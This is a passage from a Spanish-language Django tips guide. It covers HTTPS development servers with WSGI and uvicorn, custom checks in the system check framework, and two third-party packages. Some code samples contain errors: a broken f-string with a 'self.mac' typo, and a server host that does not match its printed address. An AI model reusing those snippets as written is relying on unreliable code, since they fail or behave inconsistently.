        "http://issi.local:8000",
        ]

    CSRF_COOKIE_SECURE = True
    SESSION_COOKIE_SECURE = True

Fichero de arranque con WSGI
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Debemos reescribir el fichero `wsgi` que usamos para desplegar Django:

.. code:: python

    import os
    import ssl
    from pathlib import Path
    from django.core.servers.basehttp import get_internal_wsgi_application
    from wsgiref.simple_server import make_server
    from watchfiles import run_process

    def run_server():
        # Set Django environment
        os.environ.setdefault("DJANGO_SETTINGS_MODULE", "issi.settings")
        application = get_internal_wsgi_application()

        # Set certificate paths
        cert_path = Path(__file__).parent / "certs"
        ssl_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ssl_context.load_cert_chain(
            certfile=cert_path / "issi.local.pem",
            keyfile=cert_path / "issi.local-key.pem",
        )

        # Run server with TLS
        with make_server("djangotricks.local", 8000, application) as httpd:
            httpd.socket = ssl_context.wrap_socket(httpd.socket, server_side=True)
            print("Serving on https://issi.local:8000")
            try:
                httpd.serve_forever()
            except KeyboardInterrupt:
                print("Server stopped.")

    if __name__ == "__main__":
        # Watch directories for changes
        watched_dirs = [
            str(Path(__file__).parent), # Current directory
        ]

        # Start watching and run the server with auto-reload
        run_process(
            *watched_dirs,            # Paths to watch
            target=run_server,        # Function to run
            debounce=1600,            # Debounce changes (milliseconds)
            recursive=True,           # Watch directories recursively
            debug=True                # Enable debug logging
        )

Este *script* de Python ejecuta el servidor web predeterminado de Python
con Django WSGI bajo HTTPS, monitoriza los archivos del proyecto en
busca de cambios y reinicia el servidor cada vez que se actualiza algo.

.. note::

   La dependencia `watchfiles` es un monitor de cambios en archivos basado
   en Rust. Podemos instalarlo con:

   .. code::

        pip install watchfiles

Esto me permitió ejecutar el script del servidor web con:

.. code:: python

    python run_https_wsgi_server.py

Fichero de arranque con ASGI
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Si ejecutamos el servidor con ASGI y vunicorn, por ejemplo, los cambios
son parecidos:

.. code:: shell

    pip install uvicorn
    pip install watchfiles

Y su *script* de arranque:

.. code:: python

    import os
    from pathlib import Path
    import uvicorn

    if __name__ == "__main__":
        # Set Django environment
        os.environ.setdefault("DJANGO_SETTINGS_MODULE", "issi.settings")

        # Set certificate paths
        project_root = Path(__file__).parent
        ssl_keyfile = project_root / "certs" / "issi.local-key.pem"
        ssl_certfile = project_root / "certs" / "issi.local.pem"

        # Run server with TLS
        uvicorn.run(
            "issi.asgi:application",
            host="issi.local",
            port=8000,
            ssl_keyfile=str(ssl_keyfile),
            ssl_certfile=str(ssl_certfile),
            reload=True,  # Enable autoreload
            reload_dirs=[
                str(project_root),
            ],
            reload_includes=["*.py", "*.html", "*.js", "*.css", "*.txt"],
            workers=1,
        )

Fuente: <https://www.djangotricks.com/blog/2024/12/https-for-django-development-environment/>

El sistema de comprobaciones de Django (*checks*)
------------------------------------------------------------------------

El sistema de comprobaciones es una funcionalidad de Django que nos permite
validar el sistema. La idea es detectar problemas comunes y ofrecer
sugerencias sobre cómo solucionarlos. Es extensible, por lo que podemos
añadir fácilmente nuestras propias comprobaciones.

Las comprobaciones se ejecutan mediante el comando ``check``.

También se ejecutan implícitamente antes de la mayoría de los comandos,
incluidos ``runserver`` y ``migrate``. Por rendimiento, las
comprobaciones **no se ejecutan** como parte de la pila WSGI en el
despliegue. No pasa nada porque si queremos incluirlas en nuestro
despliegue, solo hay que invocar las comprobaciones manualmente mediante
la orden ``check``.

Los errores graves impedirán que se ejecuten los comandos de Django
(como `runserver`). Los problemas menores se notifican en la consola. 

La lista de comprobaciones incluidas por defecto se pueden consultar
aquí: `System check framework`_.


Cómo escribir tus propias comprobaciones¶
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

El *framework* es flexible y  permite escribir funciones que realicen
cualquier otro tipo de comprobación que queramos. Un ejemplo de
estructura básica para una función de comprobación podría ser:

.. code:: python

   from django.core.checks import Error, register

   @register()
   def example_check(app_configs, **kwargs):
       errors = []
       # ... your check logic here
       if check_failed:
           errors.append(
               Error(
                   "an error",
                   hint="A hint.",
                   obj=checked_object,
                   id="myapp.E001",
               )
           )
       return errors


La función ``check`` debe aceptar un parámetro obligatorio,
``app_configs``. Es una lista de las aplicaciones (*apps*) que deben ser
inspeccionadas. Si es ``None``, debemos ejecutar las comprobaciones para
todas las *apps*. 

Entre los parámetros opcionales, por nombre, puede ser que venga una
entrada ``databases``. Si viene, es una lista de las bases de datos que
podemos usar para las comprobaciones, si es ``None``, las comprobaciones
no deben intentar conectarse con la base de datos.

Es necesario aceptar los parámetros ``**kwargs`` para futuras
ampliaciones.

Mensajes
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Las funciones de comprobaciones deben devolver una lista de mensajes. Si
no hay ningún problema, se debe devolver una lista vacía. Los
mensajes deben ser instancias de ``CheckMessage``. Esta clase encapsula
el mensaje de error, así como información de contexto y pistas de como
resolver el problema, así como un identificador único.

El concepto es similar a usado en el sistema de mensajes o en el módulo
de ``logging`` de Python, los mensajes incluyen un atributo ``level```,
que indica la gravedad del mensaje. Hay clases especializadas de
``CheckMessage``, definidas para cada nivel. Si se usan estas clases, no
hay que especificar ``level``, va implícito en el nombre de la clase:

- ``Debug``
- ``Info``
- ``Warning``
- ``Error``
- ``Critical``

Registrando y etiquetado de las comprobaciones
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Por último, las funciones de comprobación deben registrarse de forma
explícita. Esto se debe realizar en un fichero que se cargue cuando se
carga la aplicación, por ejemplo en el método ``AppConfir.ready()``. Se
registran con el decorador ``register(tags)(function)``.

Las etiquetas usadas en el decorador nos permiten clasificar las
funciones de comprobación. En Django 6, las etiquetas predefinidas
son las siguientes:

- ``admin``
- ``async_support``
- ``caches``
- ``commands``
- ``compatibility``
- ``database``
- ``files``
- ``mail``
- ``models``
- ``security``
- ``signals``
- ``sites``
- ``staticfiles``
- ``templates``
- ``translation``
- ``url``

Además, el decorador acepta un parámetro por nombre, ``deploy``. Es un
*booleano*, con valor por defecto ``False``. Si lo ajustamos a ```True``,
estas comprobaciones solo se realizaran si se llama a la orden
``check`` con el parámetro ``--deploy``.

En algunos casos, no es necesario registrar la función de comprobación
porque se puede aprovechar un registro existente.

Tanto los campos (``Fields``), las restricciones (``constraints``, desde
Django 6.0), los modelos (``Models``), los gestores de modelos (``model
managers``), los motores de plantillas, los *backends* de tareas y los
*backends* de bases de datos implementan un método ``check()`` que ya
está registrado.

Si pueden añadir comprobaciones adicionales extendiendo la
implementación de la clase base, realizando las comprobaciones extra que
necesites y añadiendo los mensajes resultantes a los generados por la
clase base. Es recomendable delegar cada comprobación en métodos
separados.

Considera un ejemplo en el que se implementa un campo especializado
llamado ``RangedIntegerField``. Este campo añade argumentos ``min`` y
``max`` al constructor de ``IntegerField``. Es posible añadir una
comprobación para asegurarse de que los usuarios proporcionen un valor
coherente para un rango válido (es decir, que el valor mínimo sea menor
que el máximo). El siguiente fragmento de código muestra una posible
implementación:

.. code:: python

    from django.core import checks
    from django.db import models

    class RangedIntegerField(models.IntegerField):
        def __init__(self, min=None, max=None, **kwargs):
            super().__init__(**kwargs)
            self.min = min
            self.max = max

        def check(self, **kwargs):
            # Call the superclass
            errors = super().check(**kwargs)
            # Do some custom checks and add messages to `errors`:
            errors.extend(self._check_min_max_values(**kwargs))
            # Return all errors and warnings
            return errors

        def _check_min_max_values(self, **kwargs):
            if self.min is not None and self.max is not None and self.min > self.max:
                return [
                    checks.Error(
                        f"min value [{self.min}} is greater than max value [{self.mac}].",
                        hint="Empty/Invalid range. Decrease min or increase max.",
                        obj=self,
                        id="myapp.E001",
                    )
                ]
            return []  # no error, return an empty list

Para añadir una comprobación a un modelo, el enfoque es esencialmente el
mismo, siendo la única diferencia que la comprobación es un método de
clase, no un método de instancia.

Módulos (*apps*) de terceras partes interesantes
--------------------------------------------------------------------------

``django-upgrade-report``
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Te dice cuáles de tus dependencias impiden una actualización de Django, y
en qué orden debes actualizarlas.

Antes de actualizar Django, necesitas saber si los paquetes de
los que depende tu proyecto están preparados para la nueva versión, cuáles
puedes actualizar hoy mismo y cuáles deben actualizarse junto con Django.
Averiguar esto manualmente implica revisar el registro de cambios
(*changelog*) de cada uno.

``django-upgrade-report`` analiza tu archivo de bloqueo (*lockfile*),
consulta en PyPI la información declarada por cada paquete relacionado con
Django y te ofrece un plan de actualización: primero los elementos que
bloquean el proceso, seguidos de los pasos seguros más sencillos para cada
paquete, todo ello en el orden correcto.

Se puede probar sin instalar nada con:

.. code:: shell

   uvx django-upgrade-report


``redis-search-django``
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Proporciona indexado automático y capacidad de búsqueda para modelos de
datos de Django usando *RediSearch* (que solía ser también un paquete
aparte de redis, pero desde la versión 8.x  de Redis  está incluida de
serie).


.. _Adam Johnson: https://adamj.eu/
.. _atributos de datos: https://developer.mozilla.org/en-US/docs/Learn/HTML/Howto/Use_data_attributes
.. _BASE64: https://es.wikipedia.org/wiki/Base64   
.. _Django Reset Migrations: https://simpleisbetterthancomplex.com/tutorial/2016/07/26/how-to-reset-migrations.html
.. _Django settings patterns to avoid: https://adamj.eu/tech/2022/11/24/django-settings-patterns-to-avoid/
.. _Django unique=True except for blank values: https://stackoverflow.com/questions/9808202/
.. _How to get URL of current page, including parameters: https://stackoverflow.com/questions/3248682/
.. _HTTP: https://es.wikipedia.org/wiki/Protocolo_de_transferencia_de_hipertexto
.. _HTTPS: https://es.wikipedia.org/wiki/Protocolo_seguro_de_transferencia_de_hipertexto
.. _inyección de código: https://es.wikipedia.org/wiki/Inyecci%C3%B3n_de_c%C3%B3digo,
.. _natural_key: https://docs.djangoproject.com/fr/4.2/topics/serialization/#natural-keys
.. _plantillas literales de javascript: https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Template_literals
.. _Serializing Django objects: https://docs.djangoproject.com/en/4.2/topics/serialization/#natural-keys
.. _SSL: https://es.wikipedia.org/wiki/Seguridad_de_la_capa_de_transporte
.. _System check framework: https://docs.djangoproject.com/es/6.1/ref/checks/
.. _TLS: https://es.wikipedia.org/wiki/Seguridad_de_la_capa_de_transporte
